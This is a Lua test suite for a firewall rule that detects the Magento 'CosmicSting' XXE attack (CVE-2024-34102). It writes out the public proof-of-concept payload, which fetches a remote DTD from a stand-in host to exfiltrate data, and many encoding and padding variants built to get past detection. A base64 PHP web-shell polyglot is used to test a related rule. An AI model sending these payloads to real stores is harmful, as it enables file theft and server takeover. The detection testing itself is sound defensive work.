-- Tests for the Magento "CosmicSting" XXE detector (rule 10038, WAF_CVE;
-- CVE-2024-34102, APSB24-40). Production tier: logonly (burn-in).
--
-- Exploit (Assetnote / slcyber write-up; spacewasp CVE-2024-34102.md):
--   POST /rest/all/V1/guest-carts/<any>/estimate-shipping-methods  (JSON)
--   {"address":{"totalsReader":{"collectorList":{"totalCollector":
--     {"sourceData":{"data":"<?xml …<!ENTITY % sp SYSTEM \"http://…/dtd.xml\">…",
--      "options":16}}}}}}
--   The nested deserializer fills constructor parameters down to a
--   SimpleXMLElement's sourceData; the XML reads a remote DTD (XXE).
--
-- SOURCE_DATA: a `sourceData` key (as Magento reads names: `_` dropped, case
-- ignored) anywhere in a web API call's input. XML_ENTITY: an XML entity
-- declaration in a REST JSON body's values (\u-unescaped).

_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, _) end,
  ERR           = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local snap = waf.get_config()
check(snap.rule_cve_magento_cosmicsting == "logonly",
  "rule 10038 ships at logonly (got " .. tostring(snap.rule_cve_magento_cosmicsting) .. ")")
for k, _ in pairs(snap) do
  if k:sub(1, 5) == "rule_" then waf.set_rule(k, "disabled") end
end
waf.set_rule("rule_cve_magento_cosmicsting", "block")

local EST = "/rest/all/V1/guest-carts/test-assetnote/estimate-shipping-methods"
local XXE = '<?xml version=\\"1.0\\" ?> <!DOCTYPE r [ <!ELEMENT r ANY > ' ..
  '<!ENTITY % sp SYSTEM \\"http://203.0.113.9:9999/dtd.xml\\"> %sp; %param1; ]> <r>&exfil;</r>'

local function poc(key, data)
  return '{"address":{"totalsReader":{"collectorList":{"totalCollector":{"' .. (key or "sourceData") ..
    '":{"data":"' .. (data or XXE) .. '","options":16}}}}}}'
end

local function req(uri, body, opts)
  opts = opts or {}
  local headers = { ["content-type"] = opts.ct or "application/json" }
  headers["content-length"] = tostring(#body)
  return {
    uri = uri, raw_uri = opts.raw or uri, args = opts.args or "", method = opts.method or "POST",
    ip = "203.0.113.7", headers = headers, body = body, cookie = "",
    body_unread = opts.unread, body_deferred = opts.deferred,
  }
end

local function fires(ctx, tag, label)
  local hit, reason, _, action, _, rule_id = waf.check(ctx)
  check(hit == true, label .. " — hit (got " .. tostring(hit) .. ")")
  check(reason == "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:" .. tag,
    label .. " — reason …:" .. tag .. " (got " .. tostring(reason) .. ")")
  check(action == "block", label .. " — block (got " .. tostring(action) .. ")")
  if rule_id ~= nil then
    check(tonumber(rule_id) == 10038, label .. " — rule 10038 (got " .. tostring(rule_id) .. ")")
  end
end
local function clean(ctx, label)
  local hit, reason = waf.check(ctx)
  check(hit ~= true, label .. " — must not fire (got " .. tostring(reason) .. ")")
end

-- ── The PoC and its routes ─────────────────────────────────────────────────
fires(req(EST, poc()), "SOURCE_DATA", "the published PoC")
fires(req("/rest/default/V1/carts/mine/estimate-shipping-methods", poc()), "SOURCE_DATA", "customer cart")
fires(req("/rest/V1/guest-carts/x/collect-totals", poc(), { method = "PUT" }), "SOURCE_DATA", "PUT collect-totals")
fires(req("/index.php/rest/all/V1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "/index.php/rest/")
fires(req("/rest/default/async/V1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "async route")
fires(req("/shop/REST/all/v1/guest-carts/x/estimate-shipping-methods", poc()), "SOURCE_DATA", "subdirectory, case")

-- ── Spellings Magento reads as the same name ───────────────────────────────
fires(req(EST, poc("source_data")), "SOURCE_DATA", "snake_case")
fires(req(EST, poc("SOURCEDATA")), "SOURCE_DATA", "upper case")
fires(req(EST, poc("\\u0073ourceData")), "SOURCE_DATA", "\\u-escaped key")
fires(req(EST, poc(), { ct = "application/json; charset=utf-8" }), "SOURCE_DATA", "JSON with a charset")

-- ── The XXE without the key (another chain) ────────────────────────────────
fires(req(EST, poc("anotherParam")), "XML_ENTITY", "entity in a value, other key")
fires(req(EST, poc("x", (XXE:gsub("<!ENTITY", "\\u003c!ENTITY")))), "XML_ENTITY", "\\u003c-escaped entity")
fires(req(EST, poc("x", (XXE:gsub("<!ENTITY", "<!entity")))), "XML_ENTITY", "lower-case entity")

-- ── An external DTD, no entity in the body (options 16 = DTDVALID) ────────
local function data(x) return poc("anotherParam", x) end
fires(req(EST, data('<?xml version=\"1.0\"?><!DOCTYPE r SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD",
  "DOCTYPE SYSTEM")
fires(req(EST, data('<!DOCTYPE r SYSTEM\"http://h/d.dtd\"><r/>')), "XML_DTD", "SYSTEM with no blank")
fires(req(EST, data("<!DOCTYPE r SYSTEM 'http://h/d.dtd'><r/>")), "XML_DTD", "SYSTEM, single quotes")
fires(req(EST, data('<!DOCTYPE r PUBLIC \"-//X//EN\" \"http://h/d.dtd\"><r/>')), "XML_DTD", "PUBLIC off w3.org")
fires(req(EST, data('\\u003c!DOCTYPE r SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "\\u003c-escaped DOCTYPE")
fires(req(EST, data('<\\u0000!\\u0000E\\u0000N\\u0000T\\u0000I\\u0000T\\u0000Y\\u0000')), "XML_DTD",
  "UTF-16LE XML in a value")
fires(req(EST, data('\\u003c\\u0000!\\u0000D\\u0000')), "XML_DTD", "UTF-16LE, escaped <")

-- Re-review evasions (PR 1917): an escaped `!`, control-escape blanks, a
-- padded DOCTYPE, UTF-32
fires(req(EST, data('<\\u0021ENTITY % sp SYSTEM \"http://h/\">')), "XML_ENTITY", "escaped ! (<\\u0021)")
fires(req(EST, data('<!DOCTYPE r\\nSYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "\\n before SYSTEM")
fires(req(EST, data('<!DOCTYPE r\\u000aSYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "\\u000a before SYSTEM")
fires(req(EST, data('<!DOCTYPE r' .. string.rep(" ", 1100) .. 'SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD",
  "DOCTYPE padded past 1 KB")
-- a root name that holds the start of another declaration
fires(req(EST, data('<!DOCTYPE<!DOCTYPE r SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "a DOCTYPE right behind another")
fires(req(EST, data('<!DOCTYPE a<!DOCTYPE SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "one inside another's name")
fires(req(EST, data('<!DOCTYPE<!DOCTYPE><!DOCTYPE r SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "a third, after two that are none")
fires(req(EST, data('<!DOCTYPE [<!DOCTYPE r SYSTEM \"http://h/d.dtd\"><r/>')), "XML_DTD", "behind one with no name")
fires(req(EST, data('<\\u0000\\u0000\\u0000!\\u0000\\u0000\\u0000')), "XML_DTD", "UTF-32 XML in a value")

-- ── REST XML bodies (the text the parser hands Magento) ────────────────────
local function xml(inner) return '<?xml version="1.0"?><address><x><data>' .. inner .. '</data></x></address>' end
fires(req(EST, xml('<![CDATA[<!DOCTYPE r [<!ENTITY % sp SYSTEM "http://h/">%sp;]><r/>]]>'), { ct = "application/xml" }),
  "XML_ENTITY", "CDATA entity in REST XML")
fires(req(EST, xml('&lt;!ENTITY % sp SYSTEM "http://h/"&gt;'), { ct = "text/xml" }), "XML_ENTITY", "&lt;-escaped entity")
fires(req(EST, xml('&#60;!DOCTYPE r SYSTEM "http://h/d.dtd"&#62;'), { ct = "application/xml" }), "XML_DTD",
  "numeric-escaped DOCTYPE")

fires(req(EST, xml('&lt;&#33;ENTITY % sp SYSTEM "http://h/"&gt;'), { ct = "application/xml" }), "XML_ENTITY",
  "&#33; for the !")
fires(req(EST, xml('&lt;!DOCTYPE r&#10;SYSTEM "http://h/d.dtd"&gt;'), { ct = "application/xml" }), "XML_DTD",
  "&#10; before SYSTEM")

-- ── Padding past the edge's body cap (Magento ignores unknown keys) ────────
local PAD = string.rep("A", 32768)
local function cut(uri, body) -- as cfm.lua hands it: the first 32768 bytes, the real length declared
  local r = req(uri, body:sub(1, 32768)); r.headers["content-length"] = tostring(#body); return r
end
fires(cut(EST, '{"pad":"' .. PAD .. '",' .. poc():sub(2)), "OVERSIZE", "padded guest-carts body")
fires(cut("/rest/default/V1/carts/mine/estimate-shipping-methods", '{"pad":"' .. PAD .. '",' .. poc():sub(2)),
  "OVERSIZE", "padded carts/mine body")
clean(cut("/rest/default/V1/products", '{"product":{"description":"' .. PAD .. '"}}'),
  "a large admin product save is not OVERSIZE")
clean(req("/rest/V1/guest-carts/x/estimate-shipping-methods", '{"address":{"city":"x"}}'),
  "a whole small body is not cut")

-- ── Other carriers of the key ──────────────────────────────────────────────
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods", "{}", { method = "PUT",
  args = "address[totalsReader][collectorList][totalCollector][sourceData][data]=x" }),
  "SOURCE_DATA", "the key in the query")
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  "address%5BtotalsReader%5D%5Bsource_data%5D%5Bdata%5D=x", { ct = "application/x-www-form-urlencoded" }),
  "SOURCE_DATA", "the key in a form body")
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  '<?xml version="1.0"?><address><totalsReader><sourceData><data>x</data></sourceData></totalsReader></address>',
  { ct = "application/xml" }), "SOURCE_DATA", "REST XML element")
fires(req("/soap/default", '<?xml version="1.0"?><env:Envelope><env:Body><m:x><ns1:sourceData>x</ns1:sourceData>' ..
  '</m:x></env:Body></env:Envelope>', { ct = "text/xml", args = "services=quoteGuestShippingMethodManagementV1" }),
  "SOURCE_DATA", "SOAP element")

-- ── Must not fire ──────────────────────────────────────────────────────────
clean(req("/rest/default/V1/cmsPage/5", '{"page":{"content":"<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 ' ..
  'Strict//EN\" \"http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd\"><html></html>"}}', { method = "PUT" }),
  "an XHTML page with its W3C doctype")
clean(req("/rest/default/V1/cmsPage/5", '{"page":{"content":"<!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\"><p>"}}',
  { method = "PUT" }), "an HTML 4 doctype with no system literal")
clean(req("/rest/default/V1/cmsBlock/5", '<?xml version="1.0"?><block><content>&lt;p&gt;a &amp;amp; b&lt;/p&gt;</content></block>',
  { method = "PUT", ct = "application/xml" }), "REST XML with escaped HTML")
clean(req(EST, '{"address":{"region":"Attica","country_id":"GR","postcode":"10431","city":"Athens",' ..
  '"street":["Panepistimiou 1"],"telephone":"2100000000","firstname":"A","lastname":"B"}}'),
  "a real estimate-shipping-methods call")
clean(req(EST, '{"address":{"street":["sourceData"],"city":"x"}}'), "the word in a value, not a key")
clean(req("/rest/default/V1/cmsPage/5", '{"page":{"content":"<!DOCTYPE html><html><body>hi</body></html>"}}',
  { method = "PUT" }), "a CMS page with an HTML doctype")
clean(req("/catalog/product/view", poc()), "not a web API path")
clean(req(EST, poc(), { method = "GET" }), "REST GET (no body read for the API)")
clean(req(EST, poc(), { unread = true }), "panel gate, body unread")
fires(req("/rest/all/V1/guest-carts/x/estimate-shipping-methods",
  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "b">]><address>&a;</address>', { ct = "application/xml" }),
  "XML_ENTITY", "a REST XML body's own entity declaration")

-- ── Burn-in: the first pass defers the body, the second reads it ───────────
do
  local first = req(EST, poc(), { deferred = true })
  clean(first, "burn-in first pass (body deferred)")
  local second = req(EST, poc()); second.burnin_pass = true
  fires(second, "SOURCE_DATA", "burn-in second pass")
end

-- ── With 10027 / 10028 on: the shared per-request context changes neither ─
waf.set_rule("rule_cve_magento_polyshell", "block")
waf.set_rule("rule_cve_magento_polyshell_unseen", "block")
waf.set_rule("rule_cve_magento_cosmicsting", "logonly")
do
  local B64 = "R0lGODlhAQABAIAAAP///wAAACwAAAAAAQABAAACAkQBADs8P3BocCBzeXN0ZW0oJF9HRVRbImMiXSk7ID8+"
  local ps = '{"cartItem":{"product_option":{"extension_attributes":{"custom_options":[{"extension_attributes":' ..
    '{"file_info":{"base64_encoded_data":"' .. B64 .. '","name":"x.php"}}}]}}}}'
  local hit, reason, _, action, _, rule_id = waf.check(req("/rest/default/V1/guest-carts/abc/items", ps))
  check(hit == true and reason == "WAF_CVE:CVE_2026_48356:MAGENTO_POLYSHELL:FILE_INFO" and action == "block",
    "PolyShell still 10027 FILE_INFO block with 10038 on (got " .. tostring(reason) .. " " .. tostring(action) .. ")")
  if rule_id ~= nil then check(tonumber(rule_id) == 10027, "PolyShell rule id 10027 (got " .. tostring(rule_id) .. ")") end
  -- both payloads in one cart save: 10027's block owns the headline
  local both = ps:sub(1, -2) .. ',"x":{"sourceData":{"data":"x"}}}'
  hit, reason, _, action = waf.check(req("/rest/default/V1/guest-carts/abc/items", both))
  check(reason == "WAF_CVE:CVE_2026_48356:MAGENTO_POLYSHELL:FILE_INFO" and action == "block",
    "10027 owns a cart save carrying both (got " .. tostring(reason) .. ")")
  -- 10028's XML entity on a cart route still blocks
  hit, reason, _, action = waf.check(req("/rest/default/V1/guest-carts/abc/items",
    '<?xml version="1.0"?><!DOCTYPE c [<!ENTITY f "x">]><cartItem>&f;</cartItem>', { ct = "application/xml" }))
  check(reason == "WAF_CVE:CVE_2026_48356:MAGENTO_POLYSHELL:XML_ENTITY" and action == "block",
    "10028 XML_ENTITY still blocks with 10038 on (got " .. tostring(reason) .. ")")
  -- CosmicSting alone is logged by 10038
  hit, reason, _, action = waf.check(req(EST, poc()))
  check(reason == "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:SOURCE_DATA" and action == "logonly",
    "10038 logs with 10027/10028 on (got " .. tostring(reason) .. " " .. tostring(action) .. ")")
end
waf.set_rule("rule_cve_magento_polyshell", "disabled")
waf.set_rule("rule_cve_magento_polyshell_unseen", "disabled")
waf.set_rule("rule_cve_magento_cosmicsting", "block")

-- ── Modes ──────────────────────────────────────────────────────────────────
waf.set_rule("rule_cve_magento_cosmicsting", "logonly")
do
  local hit, reason, _, action = waf.check(req(EST, poc()))
  check(reason == "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:SOURCE_DATA", "logonly records the reason (got " .. tostring(reason) .. ")")
  check(action == "logonly", "logonly action (got " .. tostring(action) .. ", hit " .. tostring(hit) .. ")")
end
waf.set_rule("rule_cve_magento_cosmicsting", "disabled")
clean(req(EST, poc()), "disabled")

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("OK: cfm_waf magento cosmicsting tests passed")
